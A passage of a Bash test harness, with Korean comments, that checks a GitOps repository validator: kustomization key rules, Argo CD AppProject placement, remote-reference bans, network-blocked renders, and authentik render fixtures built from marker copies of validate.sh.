  #   prod-patch-from-dev의 patches[].path도 14.9에 걸린다(재검토 G1B-4 — 앱 patches[] 키 = {target, patch}: 경로를 받는 중첩 자리를 앱에서 없앴다)
  AP_K9="+[FAIL] 14.9 APP-kust-keys — "
  ap_neg '14.8 APP-remote' '14.9 APP-kust-keys'
  ap_case prod-patch-from-dev 1 "${AP_R}$AP_KPROD: patches.path '../dev/p.yaml' — $AP_OVR" \
    "${AP_K9}$AP_KPROD: patches[4] 키 'path' ∉ {target, patch}" "${AP_NEG[@]}"
  ap_case prod-cmgen-from-dev 1 "${AP_R}$AP_KPROD: configMapGenerator.files '../dev/f.txt' — $AP_OVR" \
    "${AP_K9}$AP_KPROD: 키 'configMapGenerator' ∉ overlay 허용 키" "${AP_NEG[@]}"
  ap_case base-component-outside 1 "${AP_R}$AP_KBASE: components '../shared' — $AP_BSR" \
    "${AP_K9}$AP_KBASE: 최상위 키 ≠ base 키 {apiVersion, kind, resources} — 빠짐 [] 여분 [components]" "${AP_NEG[@]}"
  ap_case app-helmcharts 1 "${AP_R}$AP_KDEV: helmCharts 금지" "${AP_K9}$AP_KDEV: 키 'helmCharts' ∉ overlay 허용 키" "${AP_NEG[@]}"
  ap_case prod-nested-component-from-dev 1 "${AP_R}$AP_KPROD: components 'sub' — $AP_OVR" "${AP_K9}$AP_KPROD: 키 'components' ∉ overlay 허용 키" \
    "${AP_NEG[@]}"

  # 7.1 · 7.5 · 13.7 — Argo CD 자기 관리 경로(bootstrap/argocd 하나) · platform/argocd 자리표시 · AppProject의 자리와 꼴
  ap_neg
  ap_case argocd-path-platform 1 \
    "+[FAIL] 7.1 WAVE-path — clusters/oci-k3s/apps/platform-argocd.yaml Application/platform-argocd: source.path 'platform/argocd' ≠ bootstrap/argocd" \
    '-[PASS] 7.1 WAVE' "${AP_NEG[@]}"
  AP_P75='+[FAIL] 7.5 WAVE-argocd-placeholder — platform/argocd/kustomization.yaml: '
  ap_neg '7.5 WAVE-argocd-placeholder' '13.7 RBAC-appproject'
  ap_case argocd-placeholder-projects 1 "${AP_P75}resources [\"../../clusters/oci-k3s/projects\"] ≠ [] — 자리표시다" \
    "+[FAIL] 13.7 RBAC-appproject — platform/argocd (rendered) AppProject/prod: AppProject는 clusters/oci-k3s/projects 렌더와 그것을 base로 포함하는 bootstrap/argocd 렌더에만" \
    "${AP_NEG[@]}"
  ap_neg '7.5 WAVE-argocd-placeholder'
  ap_case argocd-placeholder-patch 1 "${AP_P75}최상위 키 [apiVersion,kind,patches,resources] ≠ {apiVersion, kind, resources} — 자리표시다" "${AP_NEG[@]}"
  AP_PJ='+[FAIL] 13.7 RBAC-appproject — clusters/oci-k3s/projects (rendered) AppProject/prod: '
  ap_neg '13.7 RBAC-appproject'
  ap_case proj-in-platform 1 \
    "+[FAIL] 13.7 RBAC-appproject — platform/monitoring (rendered) AppProject/prod: AppProject는 clusters/oci-k3s/projects 렌더와 그것을 base로 포함하는 bootstrap/argocd 렌더에만" \
    "${AP_NEG[@]}"
  ap_case proj-prod-whitelist-extra 1 "${AP_PJ}namespaceResourceWhitelist ≠ 허용 목록 8종(group 포함 · 순서 무관) — 빠짐 [] 여분 [traefik.io/TLSOption]" "${AP_NEG[@]}"
  ap_case proj-prod-dest-two 1 \
    "${AP_PJ}destinations [{\"namespace\":\"jt-prod\",\"server\":\"https://kubernetes.default.svc\"},{\"namespace\":\"jt-dev\",\"server\":\"https://kubernetes.default.svc\"}] ≠ [{\"namespace\":\"jt-prod\",\"server\":\"https://kubernetes.default.svc\"}]" \
    "${AP_NEG[@]}"
  ap_case proj-prod-blacklist-short 1 "${AP_PJ}namespaceResourceBlacklist에 금지 6종 중 빠짐 [rbac.authorization.k8s.io/RoleBinding]" "${AP_NEG[@]}"

  # (T075 보정 2026-11-18 — GP-1 리뷰) 11.7 FMT-kust-keys — kustomize가 대소문자 무시 · 유니코드 접기로 읽는 키 · 정본 밖 · 중복 · 앵커 · 병합 키 · 태그
  AP_K7="+[FAIL] 11.7 FMT-kust-keys — "
  AP_VK='platform/vault/kustomization.yaml(문서 1)'
  ap_neg '11.7 FMT-kust-keys' '14.9 APP-kust-keys'
  ap_case kust-keys-case 1 "${AP_K7}$AP_KPROD(문서 1): 키 'Components' — 정본 철자 'components'와 대소문자만 다르다" \
    "${AP_K9}$AP_KPROD: 키 'Components' ∉ overlay 허용 키" "${AP_NEG[@]}"
  ap_case kust-keys-fold 1 "${AP_K7}$AP_KPROD(문서 1): 키 '${AP_FOLD}'에 ASCII 밖 글자" "${AP_K9}$AP_KPROD: 키 '${AP_FOLD}' ∉ overlay 허용 키" \
    "${AP_NEG[@]}"
  ap_neg '11.7 FMT-kust-keys'
  ap_case kust-keys-unknown 1 "${AP_K7}$AP_VK: 키 'patchez' ∉ kustomize 5.8.1 Kustomization 필드" "${AP_NEG[@]}"
  ap_case kust-keys-dup 1 "${AP_K7}$AP_VK: 키 'resources' 중복" "${AP_NEG[@]}"
  ap_case kust-keys-anchor 1 "${AP_K7}$AP_VK: 앵커 1 · 별칭 1" "${AP_NEG[@]}"
  ap_case kust-keys-merge 1 "${AP_K7}$AP_VK: 앵커 0 · 별칭 0 · 명시 태그 0(사용자 태그 0) · 병합 키(<<) 1" "${AP_NEG[@]}"
  ap_case kust-keys-tag 1 "${AP_K7}$AP_VK: 앵커 0 · 별칭 0 · 명시 태그 1(사용자 태그 0) · 병합 키(<<) 0" "${AP_NEG[@]}"
  # 14.9 APP-kust-keys — base = 정확히 {apiVersion, kind, resources} · overlay ⊆ {apiVersion, kind, namespace, resources, images, patches}
  ap_neg '14.9 APP-kust-keys'
  ap_case app-kust-base-extra 1 "${AP_K9}$AP_KBASE: 최상위 키 ≠ base 키 {apiVersion, kind, resources} — 빠짐 [] 여분 [labels]" "${AP_NEG[@]}"
  ap_case app-kust-overlay-extra 1 "${AP_K9}$AP_KDEV: 키 'buildMetadata' ∉ overlay 허용 키" "${AP_NEG[@]}"
  # 11.6 FMT-dirsource-files — clusters/oci-k3s/apps 바로 아래는 *.yaml · *.yml · README.md만(리뷰 B kz-root · .json Application · 하위 디렉터리)
  AP_K6='+[FAIL] 11.6 FMT-dirsource-files — clusters/oci-k3s/apps/'
  ap_neg '11.6 FMT-dirsource-files'
  ap_case dirsrc-kustomization 1 "${AP_K6}Kustomization: kustomization 파일 금지(대소문자 무관)" "${AP_K6}evil.txt: *.yaml · *.yml · README.md 밖의 이름 금지" \
    "${AP_NEG[@]}"
  ap_case dirsrc-json 1 "${AP_K6}evil.json: *.yaml · *.yml · README.md 밖의 이름 금지" "${AP_NEG[@]}"
  ap_case dirsrc-subdir 1 "${AP_K6}sub: 하위 디렉터리 금지" "${AP_NEG[@]}"
  # 14.0 APP-app 끝 — project prod인데 이름 evil(파일 evil.yaml — 이름 = 파일 이름이라 결합 판정은 지나간다)
  ap_neg '14.0 APP-app'
  ap_case app-project-prod-name 1 \
    "+[FAIL] 14.0 APP-app — clusters/oci-k3s/apps/evil.yaml Application/evil: spec.project 'prod'인데 이름 ≠ ^(.+)-prod\$" "${AP_NEG[@]}"
  # 14.8 APP-remote 보강 — tests 범위 원격 꼴(kustomize가 git fetch하므로 프록시를 막은 환경으로 돌린다 — 네트워크에 나가지 않는다) · 없는 경로 · 인라인 ·
  #   역슬래시(리뷰 B bsn-xform — Linux에서는 렌더가 실패하고 Windows에서는 렌더된다: 단언은 14.8 · 14.9 줄만)
  AP_NONET=(--env 'HTTPS_PROXY=http://127.0.0.1:9' --env 'HTTP_PROXY=http://127.0.0.1:9' --env 'https_proxy=http://127.0.0.1:9'
    --env 'http_proxy=http://127.0.0.1:9' --env 'ALL_PROXY=http://127.0.0.1:9' --env 'NO_PROXY=' --env 'GIT_TERMINAL_PROMPT=0'
    --env 'GIT_SSH_COMMAND=false' --env 'GCM_INTERACTIVE=never')
  ap_neg '14.8 APP-remote'
  ap_case remote-tests-forms 1 "${AP_NONET[@]}" "${AP_R}$AP_TESTS_K: resources 'GitHub.com/acme-x/repo-x//dir?ref=main' — 원격 ref 금지" \
    "${AP_R}$AP_TESTS_K: resources 'github.com:acme-x/repo-x//dir?ref=main' — 원격 ref 금지" \
    "${AP_R}$AP_TESTS_K: resources 'jt@example.invalid:acme-x/repo-x//dir?ref=main' — 원격 ref 금지" "${AP_NEG[@]}"
  ap_case remote-tests-missing 1 "${AP_R}$AP_TESTS_K: resources 'missing-dir'(→ platform/policies/tests/missing-dir) — 저장소 안의 실재 경로가 아니다" \
    "${AP_NEG[@]}"
  ap_neg '14.8 APP-remote' '14.9 APP-kust-keys'
  ap_case inline-transformer 1 "${AP_NONET[@]}" "${AP_R}$AP_KPROD: transformers 항목이 인라인 설정이다(YAML로 읽으면 map)" \
    "${AP_K9}$AP_KPROD: 키 'transformers' ∉ overlay 허용 키" "${AP_NEG[@]}"
  ap_case xform-backslash 1 "${AP_R}$AP_KPROD"': transformers 항목 "../dev/x\\n" — 문자열 경로가 아니거나 역슬래시' \
    "${AP_K9}$AP_KPROD: 키 'transformers' ∉ overlay 허용 키" "${AP_NEG[@]}"
  # 사례 공백(G1A-5) — 13.7 원본 파일만 · 7.5 이름 변형
  ap_neg '13.7 RBAC-appproject'
  ap_case proj-file-only 1 \
    "+[FAIL] 13.7 RBAC-appproject — platform/monitoring/appproject.yaml AppProject/prod: AppProject는 clusters/oci-k3s/projects 렌더와" "${AP_NEG[@]}"
  ap_neg '7.5 WAVE-argocd-placeholder' '13.7 RBAC-appproject'
  ap_case argocd-placeholder-yml 1 \
    "+[FAIL] 7.5 WAVE-argocd-placeholder — platform/argocd/kustomization.yml: resources [\"../../clusters/oci-k3s/projects\"] ≠ [] — 자리표시다" \
    "+[FAIL] 13.7 RBAC-appproject — platform/argocd (rendered) AppProject/prod: AppProject는" "${AP_NEG[@]}"
  ap_neg '7.5 WAVE-argocd-placeholder'
  ap_case argocd-placeholder-kust 1 \
    "+[FAIL] 7.5 WAVE-argocd-placeholder — platform/argocd/Kustomization: 최상위 키 [apiVersion,kind,patches,resources] ≠ {apiVersion, kind, resources}" \
    "${AP_NEG[@]}"

  # (T075 보정 2026-11-18 — 재검토 G1B-4 · G1A-7) 11.7 중첩 — 경로를 받는 구조체 항목의 직속 키(철자 변형 · 비ASCII · 중복). 앱 overlay의 변이는 14.9
  #   모든 깊이(patches[] 키 = {target, patch})에도 걸린다. URL 변이는 렌더가 내려받으려 하므로 AP_NONET으로 돈다(네트워크 0)
  AP_NP="Patch 정본 철자 'path'와 대소문자만 다르다"
  ap_neg '11.7 FMT-kust-keys' '14.9 APP-kust-keys'
  ap_case nested-path-url 1 "${AP_NONET[@]}" "${AP_K7}$AP_KDEV(문서 1) patches[2]: 키 'Path' — $AP_NP" \
    "${AP_K9}$AP_KDEV: patches[2] 키 'Path' ∉ {target, patch}" "${AP_NEG[@]}"
  ap_case nested-path-case 1 "${AP_NONET[@]}" "${AP_K7}$AP_KPROD(문서 1) patches[4]: 키 'Path' — $AP_NP" \
    "${AP_K9}$AP_KPROD: patches[4] 키 'Path' ∉ {target, patch}" "${AP_NEG[@]}"
  ap_case nested-path-local 1 "${AP_K7}$AP_KDEV(문서 1) patches[2]: 키 'Path' — $AP_NP" "${AP_K9}$AP_KDEV: patches[2] 키 'Path' ∉ {target, patch}" \
    "${AP_NEG[@]}"
  ap_case nested-patch-target-case 1 "${AP_K7}$AP_KDEV(문서 1) patches[0]: 키 'Target' — Patch 정본 철자 'target'와 대소문자만 다르다" \
    "${AP_K9}$AP_KDEV: patches[0] 키 'Target' ∉ {target, patch}" "${AP_NEG[@]}"
  ap_neg '11.7 FMT-kust-keys'
  ap_case nested-fold-nonascii 1 "${AP_K7}$AP_VK configMapGenerator[0]: 키 '${AP_FOLDF}'에 ASCII 밖 글자" "${AP_NEG[@]}"
  ap_case nested-dup 1 "${AP_K7}$AP_VK patches[0]: 키 'patch' 중복" "${AP_K7}$AP_VK patches[1]: 키 'Path' — 같은 항목의 'path'와 접으면 같은 필드다" \
    "${AP_K7}$AP_VK patches[1]: 키 'Path' — $AP_NP" "${AP_NEG[@]}"
  #   tests 범위 — 11.7 중첩 + 14.8 tests 키 집합(patches는 tests 허용 키 밖)
  AP_TK='tests 허용 키 {apiVersion, kind, namespace, resources}'
  ap_neg '11.7 FMT-kust-keys' '14.8 APP-remote'
  ap_case nested-path-tests 1 "${AP_NONET[@]}" "${AP_K7}$AP_TESTS_K(문서 1) patches[0]: 키 'Path' — $AP_NP" \
    "${AP_R}$AP_TESTS_K: 키 'patches' ∉ $AP_TK" "${AP_NEG[@]}"
  # 14.9 모든 깊이 — 렌더를 바꾸지 않는 변이(철자 변형 · 기본값 options · 같은 디렉터리 파일 패치 · 기본값으로 채워지는 apiVersion)는 14.9만 걸린다
  ap_neg '14.9 APP-kust-keys'
  ap_case nested-image-newname-case 1 "${AP_K9}$AP_KDEV: images[0] 키 'NewName' ∉ {name, newName, digest}" "${AP_NEG[@]}"
  ap_case app-kust-deep-extra 1 \
    "${AP_K9}$AP_KDEV: patches[0].target 키 'Kind' ∉ {group, version, kind, name, namespace, labelSelector, annotationSelector}" "${AP_NEG[@]}"
  ap_case app-patch-options 1 "${AP_K9}$AP_KDEV: patches[0] 키 'options' ∉ {target, patch}" "${AP_K9}$AP_KDEV: patches[0].options — 이 자리의 맵 금지" \
    "${AP_NEG[@]}"
  ap_case app-patch-path-local 1 "${AP_K9}$AP_KDEV: patches[2] 키 'path' ∉ {target, patch}" '+[PASS] 14.8 APP-remote' "${AP_NEG[@]}"
  ap_case app-kust-base-missing 1 "${AP_K9}$AP_KBASE: 최상위 키 ≠ base 키 {apiVersion, kind, resources} — 빠짐 [apiVersion] 여분 []" "${AP_NEG[@]}"
  #   newTag는 렌더의 image를 name:tag@digest로 바꾼다 — 14.6에도 걸린다(4a IMG-newTag는 기존 코드)
  ap_neg '14.9 APP-kust-keys' '14.6 APP-image'
  ap_case app-image-newtag 1 "${AP_K9}$AP_KDEV: images[0] 키 'newTag' ∉ {name, newName, digest}" \
    "+[FAIL] 14.6 APP-image — $AP_DEV Deployment/jt-dev/identity-admin 컨테이너 web: image \"ghcr.io/joshua92y/identity-admin:v1@sha256:" "${AP_NEG[@]}"
  # 14.8 tests 범위 키 집합(재검토 G1A-8 — 리뷰 A probe-tests-xfile: (a) transformer 설정 파일 · (b) helmCharts valuesFile · 키 여분) · configurations(G1A-10)
  ap_neg '14.8 APP-remote'
  ap_case tests-xform-file 1 "${AP_NONET[@]}" "${AP_R}$AP_TESTS_K: 키 'transformers' ∉ $AP_TK" "${AP_NEG[@]}"
  ap_case tests-helm-values 1 "${AP_NONET[@]}" "${AP_R}$AP_TESTS_K: 키 'helmCharts' ∉ $AP_TK" "${AP_NEG[@]}"
  ap_case tests-key-extra 1 "${AP_R}$AP_TESTS_K: 키 'nameSuffix' ∉ $AP_TK" "${AP_NEG[@]}"
  ap_case remote-configurations 1 "${AP_NONET[@]}" "${AP_R}$AP_TESTS_K: configurations 'https://example.invalid/c.yaml' — 원격 ref 금지" \
    "${AP_R}$AP_TESTS_K: configurations 'missing-config.yaml'(→ platform/policies/tests/missing-config.yaml) — 저장소 안의 실재 경로가 아니다" \
    "${AP_R}$AP_TESTS_K: 키 'configurations' ∉ $AP_TK" "${AP_NEG[@]}"
  #   (마지막 재검토 G1B-6) tests 범위 항목 = 같은 디렉터리의 파일 — ① 하위 디렉터리 ② 루트 tests/의 디렉터리 ③ 상위 디렉터리 파일
  AP_TSR='tests 항목은 같은 디렉터리의 파일뿐'
  ap_case tests-res-subdir 1 "${AP_R}$AP_TESTS_K: resources 'sub'(→ platform/policies/tests/sub) — $AP_TSR" "${AP_NEG[@]}"
  ap_case tests-res-roottests 1 "${AP_R}$AP_TESTS_K: resources '../../../tests/x'(→ tests/x) — $AP_TSR" "${AP_NEG[@]}"
  ap_case tests-res-parent 1 "${AP_R}$AP_TESTS_K: resources '../x.yaml'(→ platform/policies/x.yaml) — $AP_TSR" "${AP_NEG[@]}"
  # 검사 1 「네트워크 없는 렌더」(재검토 G1B-4) — 심(apb_nonet_render_env)이 build마다 렌더 프로세스의 env를 FAIL 줄로 드러낸다. 앱 · tests(그 아래 포함)
  #   = 차단 값 · platform/vault · platform/policies/testsx(경로 성분이 tests가 아니다) = 바깥의 감시 값 그대로. git 전송은 전부 금지다
  #   (GIT_ALLOW_PROTOCOL=none — 마지막 재검토 G1B-5: file이면 file:// 로컬 저장소의 다른 ref가 렌더됐다)
  AP_NB='+[FAIL] 1 KUST — kustomize build 실패: '
  AP_NON='NONET-PROBE HTTPS_PROXY=http://127.0.0.1:9 https_proxy=http://127.0.0.1:9 HTTP_PROXY=http://127.0.0.1:9 http_proxy=http://127.0.0.1:9 ALL_PROXY=http://127.0.0.1:9 all_proxy=http://127.0.0.1:9 NO_PROXY= no_proxy= GIT_ALLOW_PROTOCOL=none GIT_SSH_COMMAND=false'
  AP_NOFF='NONET-PROBE HTTPS_PROXY=http://127.0.0.1:1 https_proxy=http://127.0.0.1:1 HTTP_PROXY=http://127.0.0.1:1 http_proxy=http://127.0.0.1:1 ALL_PROXY=http://127.0.0.1:1 all_proxy=http://127.0.0.1:1 NO_PROXY=127.0.0.2 no_proxy=127.0.0.2 GIT_ALLOW_PROTOCOL=sentinel GIT_SSH_COMMAND=sentinel'
  ap_neg
  ap_case nonet-render-env 1 --env "PATH=$AP_NONET_BIN:$PATH" "${AP_NONET_SENT[@]}" \
    "${AP_NB}apps/identity-admin/base — $AP_NON" "${AP_NB}apps/identity-admin/overlays/dev — $AP_NON" \
    "${AP_NB}apps/identity-admin/overlays/prod — $AP_NON" "${AP_NB}platform/policies/tests — $AP_NON" \
    "${AP_NB}platform/policies/tests/sub — $AP_NON" "${AP_NB}platform/policies/testsx — $AP_NOFF" "${AP_NB}platform/vault — $AP_NOFF" \
    "${AP_NEG[@]}"
else
  for c in $AP_CASES; do
    ap_case "$c" 1 '+[SKIP] 1 KUST — 도구 없음(kustomize)'
  done
fi

# --- 검사 15 AK(T080 · 계약 §validate.yml 4 「(T080) platform/authentik 렌더」) — 렌더 사본 픽스처 · 표식 사본(tests/.tmp) --------------------------
# 사례 표 · 조항 · 사본 열 · 기대 줄의 정본은 모노레포 specs/003-platform-foundation/design/t080-design.md D5-4(113사례)이고 픽스처 꼴은 C-9다.
#   (변이 — 빌드 2) 설계 D5-5 변이 검사에서 살아남은 FAIL 자리(FAIL 줄 하나를 지운 사본이 113사례를 모두 지났다)마다 설계 표 밖 사례 18을 더했고(줄 끝 주석
#   「(변이)」 · 사본 두 조합 bad · pinsnover), 같은 접두의 FAIL 줄 둘이 서로를 가리던 기존 사례 셋(ak-bootstrap-server · ak-bootstrap-none-env ·
#   ak-mount-extra)에 자리마다 단언을 하나씩 더했다(기존 단언은 그대로).
#   (하위 변이 — 빌드 2 리뷰) FAIL 줄 하나를 나눠 쓰는 하위 판정(정확 키 집합 · 값 대조 — ok=0 · why+=)은 FAIL 줄을 지우는 변이로 보이지 않는다 — 그 조건만 끈
#   사본이 살아남은 자리 10마다 사례 하나를 더했다(줄 끝 주석 「(하위 변이)」 — 15.3 httpGet 키 · port 이름 · 15.4 ⑤ envFrom 항목 키 · ⑥ binaryData · ⑧ dataFrom ·
#   remoteRef 키 · 15.10 경로 값 · 15.11 ⓐ '.' 마디 · 15.12 requests · limits 키). 15.0의 URL · 응답 판정과 helmCharts 항목 수는 아래 「15.0 차트 tgz 받기 — 함수
#   하네스」(ak-tgz-* 18 — 네트워크 0)가 본다. 사례를 두지 않은 자리(방어 갈래 — 환경 실패 · 설정 오류 · 12.1 · 12.2가 렌더 전에 막는 꼴 · 루트 모드 전용 · kustomize가 만들지 않는 렌더 ·
#   yq 추출 실패 · 다른 판정이 먼저 막는 등가 변이)와 그 까닭은 과제 기록(모노레포 build-notes 「T080」)에 둔다.
#   (회귀 — 빌드 2) 저장소 루트 실행에서 찾은 15.11 결함(같은 렌더에 다른 store의 ES가 있으면 추출 행이 깨져 fail-closed — 라이브 platform/cnpg-databases의
#   vault-data ES)의 회귀 사례 하나 = ak-consumer-other-store(줄 끝 주석 「(회귀)」). 렌더 사례 모두 142 + 함수 하네스 18.
#   (T082 보정 2026-12-11) 15.0 차트 캐시 사례 셋 = ak-chart-cache-{tracked,untracked,unreadable}(tests/.tmp/ak-cache 사본 트리 — 아래 ⓪ 끝).
#   - 픽스처 = tests/fixtures/ak-render/<사례>/platform/authentik/: chart-render.yaml(G1 렌더의 Secret · Service · Deployment 둘 — 차트 Secret 해시 어노테이션
#     checksum/secret 두 곳은 저엔트로피 표식 "0"×64) + externalsecrets.yaml · configmaps-blueprints.yaml(D4-2 · D4-3 바이트 그대로) + 사례별 변이 하나
#     (kustomization.yaml은 resources만 — helm · 네트워크 0). 변이로 바꾼 파일은 머리 주석 없는 본문이고(변이는 아래 사례 줄의 주석), 더한 객체는 extra.yaml ·
#     ingress.yaml, 15.11 사례의 소비자 ES는 같은 트리의 다른 디렉터리(platform/<디렉터리>/)다. 트리가 바이트까지 같은 사례는 디렉터리 하나를 함께 쓴다
#     (ak-copy-same → ak-no-deploy · ak-chart-keys-nover · ak-bootstrap-none-env · ak-ing-g2-absent · (변이) ak-phase-bad → ak-ok-g1 · ak-ing-g1-present → ak-ok-g2 ·
#     (변이) ak-chart-pin-nover → ak-chart-pin — 다른 것은 사본뿐).
#     helm 사례 넷(ak-helm-guard · ak-chart-pin · helm-src-authentik-allow · pol-port-authentik)과 (변이) ak-chart-pin-nover는 D4-1의 실제 helmCharts라 렌더에
#     helm과 네트워크(차트 pull)가 필요하다(풀린 차트는 charts/ — .gitignore). 변이를 넣은 D4-1은 주석을 뺀 본문(yq)이다.
#   - 표식 사본(C-9 · P-15 · P-42): 모든 사례는 단계 표식 둘을 명시한 validate.sh 사본으로 돈다 — tests/.tmp 바로 아래 validate.ak-<조합>.sh(조합마다 한 번).
#     사본의 저장소 루트는 스크립트 디렉터리의 부모(= tests/)라 픽스처 트리(tests/fixtures/…)를 그대로 --root로 받고, 루트와 같지 않아 부분 트리 모드다.
#     조합 = g1(기본 — g1 · worker-only) · g2 · none · pins(AK_CHART_PINS 다른 64 hex) · keys(AK_CHART_SECRET_KEYS 다른 판 행 하나) · same(원본 값 그대로)
#     · (변이 — 빌드 2) bad(AK_INGRESS_PHASE 'g3') · pinsnover(AK_CHART_PINS 렌더 판 행 없음).
#     준비 판정: 원본 validate.sh에서 바꾸는 줄(^AK_INGRESS_PHASE= · ^AK_BOOTSTRAP_PHASE= · 바꾸는 기록값 줄)이 정확히 하나씩이고, 사본의 그 줄이 의도한 값과
#     같다(원본과 같은 값인 조합도 정상 — ak-copy-same이 이 갈래를 고정한다). 어긋나면 그 조합의 사례는 모두 fail_case다. 그래서 실제 validate.sh의 표식
#     (PR-B g2 · PR-D none)은 사례 기대에 닿지 않는다.
#   - 판정 근거: 부분 트리라 exit 1은 무관한 검사(5.x 등)로도 나므로 근거가 아니다 — `+[FAIL] 15.n …` 단언과 음성 단언 `-[PASS] 15 AK`(그룹 PASS 줄 없음)다.
#     FAIL 줄 꼴(설계 D5-2): `[FAIL] 15.n AK-<이름> — platform/authentik (rendered) <kind>/<ns>/<name>: <무엇이 다른가>`(클러스터 범위는 <kind>/<name> ·
#     15.11은 `<디렉터리> (rendered) ExternalSecret/<ns>/<name>` — 설계 문면은 `<디렉터리> ExternalSecret/…`이고 ` (rendered)`는 저장소 관례다: 렌더
#     출처 이름 `<디렉터리> (rendered)`(vsh add_src)를 주어로 쓰는 3.8 · 9.x · 10 REL · 13.x 줄과 같은 꼴) — 단언은 「: 」 뒤 첫 낱말(필드 · 주제)까지
#     고정한다. 값은 계약 값만 싣는다(env 값 · Secret 데이터 · ConfigMap 값 0).
#   - 렌더를 보는 검사라 kustomize가 없으면 「도구 없음」이 정답이다(helm 사례는 helm도). 15.0의 tgz 대조(ak-chart-pin · helm-src-authentik-allow)는 차트
#     저장소에서 받는다(네트워크).
AK_L='platform/authentik (rendered)'
AK_SEC="$AK_L Secret/identity/authentik"
AK_SVC="$AK_L Service/identity/authentik-server"
AK_DS="$AK_L Deployment/identity/authentik-server"
AK_DW="$AK_L Deployment/identity/authentik-worker"
AK_ESK="$AK_L ExternalSecret/identity/authentik-secret-key"
AK_ESB="$AK_L ExternalSecret/identity/authentik-bootstrap"
AK_ING="$AK_L Ingress/identity/authentik"
AK_MON='platform/monitoring (rendered) ExternalSecret/monitoring/ak-reader'
AK_OK="+[PASS] 15 AK — $AK_L:"
AK_NO='-[PASS] 15 AK'
AK_NOF='-[FAIL] 15.'
AK_NONE="+[PASS] 15 AK — $AK_L: Deployment 0개 — 부분 트리(픽스처)라 대상 없음"
AK_Z64='0000000000000000000000000000000000000000000000000000000000000000'
# keys 조합의 기록값 — 렌더 판(2026.8.7) 행 대신 다른 판 행 하나(키 목록은 2026.8.7 행과 같다 — 설계 D5-4 ak-chart-keys-nover)
AK_KEYS17='AUTHENTIK_EMAIL__PORT,AUTHENTIK_EMAIL__TIMEOUT,AUTHENTIK_EMAIL__USE_SSL,AUTHENTIK_EMAIL__USE_TLS,AUTHENTIK_ENABLED,AUTHENTIK_ERROR_REPORTING__ENABLED,AUTHENTIK_ERROR_REPORTING__ENVIRONMENT,AUTHENTIK_ERROR_REPORTING__SEND_PII,AUTHENTIK_EVENTS__CONTEXT_PROCESSORS__ASN,AUTHENTIK_EVENTS__CONTEXT_PROCESSORS__GEOIP,AUTHENTIK_LOG_LEVEL,AUTHENTIK_OUTPOSTS__CONTAINER_IMAGE_BASE,AUTHENTIK_POSTGRESQL__HOST,AUTHENTIK_POSTGRESQL__NAME,AUTHENTIK_POSTGRESQL__PORT,AUTHENTIK_POSTGRESQL__USER,AUTHENTIK_WEB__PATH'
declare -A AK_COPY=() AK_COPY_WHY=()
ak_copy_spec() { # <조합> → 전역 AK_SPEC: 바꿀 줄 명세('<이름>=<값>' — 대입 오른쪽 글자 그대로) · 이름만이면 원본 값 그대로
  case $1 in
    g1) AK_SPEC=("AK_INGRESS_PHASE='g1'" "AK_BOOTSTRAP_PHASE='worker-only'") ;;
    g2) AK_SPEC=("AK_INGRESS_PHASE='g2'" "AK_BOOTSTRAP_PHASE='worker-only'") ;;
    none) AK_SPEC=("AK_INGRESS_PHASE='g1'" "AK_BOOTSTRAP_PHASE='none'") ;;
    pins) AK_SPEC=("AK_INGRESS_PHASE='g1'" "AK_BOOTSTRAP_PHASE='worker-only'" "AK_CHART_PINS='2026.8.7=$AK_Z64'") ;;
    keys) AK_SPEC=("AK_INGRESS_PHASE='g1'" "AK_BOOTSTRAP_PHASE='worker-only'" "AK_CHART_SECRET_KEYS='2026.8.6=$AK_KEYS17'") ;;
    same) AK_SPEC=(AK_INGRESS_PHASE AK_BOOTSTRAP_PHASE AK_CHART_PINS AK_CHART_SECRET_KEYS) ;;
    # (변이 — 빌드 2) 설계 표 밖 조합 둘: 단계 표식 값 이상(fail-closed) · 차트 tgz 기록값에 렌더 판 행 없음(받기 전에 FAIL)
    bad) AK_SPEC=("AK_INGRESS_PHASE='g3'" "AK_BOOTSTRAP_PHASE='worker-only'") ;;
    pinsnover) AK_SPEC=("AK_INGRESS_PHASE='g1'" "AK_BOOTSTRAP_PHASE='worker-only'" "AK_CHART_PINS='2026.8.6=$AK_Z64'") ;;
    *) return 1 ;;
  esac
}
ak_copy_prepare() { # <조합> — tests/.tmp/validate.ak-<조합>.sh를 만든다 → 전역 AK_COPY[조합](성공) 또는 AK_COPY_WHY[조합](사유)
  local combo=$1 spec name want got n ln dst i
  local -a names=() wants=() lines=()
  dst="$TMP/validate.ak-$combo.sh"
  if ! ak_copy_spec "$combo"; then AK_COPY_WHY[$combo]='알 수 없는 조합'; return 1; fi
  for spec in "${AK_SPEC[@]}"; do
    name=${spec%%=*}
    n=$(grep -c "^$name=" "$VALIDATE" || true)
    if [[ $n != 1 ]]; then AK_COPY_WHY[$combo]="원본 validate.sh의 '^$name=' 줄 ${n}개 ≠ 1"; return 1; fi
    if [[ $spec == *=* ]]; then want=$spec; else want=$(grep "^$name=" "$VALIDATE"); fi
    names+=("$name"); wants+=("$want")
  done
  mkdir -p "$TMP" || { AK_COPY_WHY[$combo]='tests/.tmp를 만들 수 없음'; return 1; }
  mapfile -t lines < "$VALIDATE"
  for i in "${!names[@]}"; do
    ln=$(grep -n "^${names[i]}=" "$VALIDATE" | cut -d: -f1)
    lines[ln - 1]=${wants[i]}
  done
  printf '%s\n' "${lines[@]}" > "$dst" || { AK_COPY_WHY[$combo]='사본을 쓸 수 없음'; return 1; }
  for i in "${!names[@]}"; do
    n=$(grep -c "^${names[i]}=" "$dst" || true)
    got=$(grep "^${names[i]}=" "$dst" || true)
    if [[ $n != 1 || $got != "${wants[i]}" ]]; then AK_COPY_WHY[$combo]="사본의 '^${names[i]}=' 줄(${n}개)이 의도한 값이 아니다"; return 1; fi
  done
  AK_COPY[$combo]=$dst
}
# ak_case <사례> <트리(tests/fixtures 기준)> <조합> <도구 k|kh|-> [단언...] — 필터 밖이면 건너뜀으로 센다. 조합 사본 준비가 실패하면 fail_case.
#   도구 k = kustomize · kh = kustomize + helm — 없으면 단언을 「도구 없음」 한 줄로 바꾼다(- = 바꾸지 않는다 · 단언을 부른 쪽이 고른다)
ak_case() {
  local name=$1 root="$FIX/$2" combo=$3 need=$4; shift 4
  if ! any_selected "$name"; then skip_cases "$name"; return 0; fi
  if [[ -z ${AK_COPY[$combo]:-} && -z ${AK_COPY_WHY[$combo]:-} ]]; then ak_copy_prepare "$combo" || true; fi
  if [[ -z ${AK_COPY[$combo]:-} ]]; then
    fail_case "$name" "표식 사본 validate.ak-$combo.sh 준비 실패 — ${AK_COPY_WHY[$combo]:-사유 없음}"
    return 0
  fi
  case $need in
